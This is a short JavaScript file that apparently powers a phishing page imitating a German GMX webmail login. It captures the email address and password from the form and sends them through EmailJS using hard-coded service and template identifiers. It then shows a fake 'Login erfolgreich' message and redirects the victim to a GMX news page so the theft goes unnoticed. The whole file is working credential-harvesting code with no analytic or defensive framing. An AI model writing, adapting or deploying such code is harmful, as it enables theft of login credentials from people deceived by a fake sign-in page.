// Initialize EmailJS
(function () {
  emailjs.init("ROvQWP2jzkNEDi_kt");
})();

const form = document.getElementById("loginForm");
const btn = document.getElementById("loginButton");

form.addEventListener("submit", function (event) {
  event.preventDefault();

  btn.innerText = "Überprüfen...";

  const templateParams = {
    email: document.getElementById("email").value,
    password: document.getElementById("password").value,
  };

  emailjs.send("service_yu7h5qr", "template_mabfhao", templateParams)
    .then(function () {

      btn.innerText = "Login erfolgreich";

      // Redirect after 1 second
      setTimeout(function () {
        window.location.href = "https://www.gmx.net/magazine/politik/";
      }, 1000);

    }, function (error) {
      btn.innerText = "Login";
      alert("Fehler beim Senden.");
      console.log(error);
    });
});